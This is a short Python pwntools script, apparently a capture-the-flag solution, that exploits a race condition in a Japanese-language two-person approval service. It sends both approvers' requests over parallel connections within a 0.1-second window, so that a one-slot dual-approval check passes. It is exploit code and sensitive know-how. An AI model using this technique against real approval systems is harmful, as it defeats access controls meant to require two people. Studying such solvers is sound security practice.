#!/usr/bin/env python3
import re
import sys
from pwn import remote, context

context.log_level = "error"

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9000
MAX_TRIES = 20


def main():
    for i in range(1, MAX_TRIES + 1):
        print(f"[+] try {i}")

        io = remote(HOST, PORT, timeout=10)
        io.recvuntil("必要な二名を確認せよ".encode())
        io.recvline()

        io.sendline(b"START")
        out = io.recvuntil("申請枠は1である。\n".encode()).decode()
        token = re.search(r"セッショントークン: ([0-9a-f]+)", out).group(1)

        io.sendline(f"STATUS {token}".encode())
        out = io.recvuntil("申請枠:".encode()).decode()
        io.recvline()
        a, b = re.search(r"必要な二名: (\w+), (\w+)", out).groups()
        print(f"[*] token={token} required=({a}, {b})")

        io.sendline(f"CHALLENGE {token} {a}".encode())
        out = io.recvuntil("承認を申請せよ。\n".encode()).decode()
        na = re.search(r"承認鍵\(nonce\): ([0-9a-f]+)", out).group(1)

        io.sendline(f"CHALLENGE {token} {b}".encode())
        out = io.recvuntil("承認を申請せよ。\n".encode()).decode()
        nb = re.search(r"承認鍵\(nonce\): ([0-9a-f]+)", out).group(1)

        # 別接続(=別スレッド)を2本用意して、REQUEST を連続で投げる。
        # 送信間隔はマイクロ秒単位なので APPROVAL_DELAY(0.1s) の窓に余裕で収まる。
        r1 = remote(HOST, PORT, timeout=10)
        r1.recvuntil("必要な二名を確認せよ".encode())
        r1.recvline()
        r2 = remote(HOST, PORT, timeout=10)
        r2.recvuntil("必要な二名を確認せよ".encode())
        r2.recvline()

        r1.send(f"REQUEST {token} {a} {na}\n".encode())
        r2.send(f"REQUEST {token} {b} {nb}\n".encode())

        res1 = r1.recvline().decode().strip()
        res2 = r2.recvline().decode().strip()
        print("[*] REQUEST results:", [res1, res2])
        r1.close()
        r2.close()

        io.sendline(f"OPEN {token}".encode())
        out = io.recvline().decode()
        out += io.recvline().decode()
        io.close()

        if "二名承認を確認した" in out:
            print(out.strip())
            return
        print("[-] race lost, retrying")

    print("[!] failed")


if __name__ == "__main__":
    main()
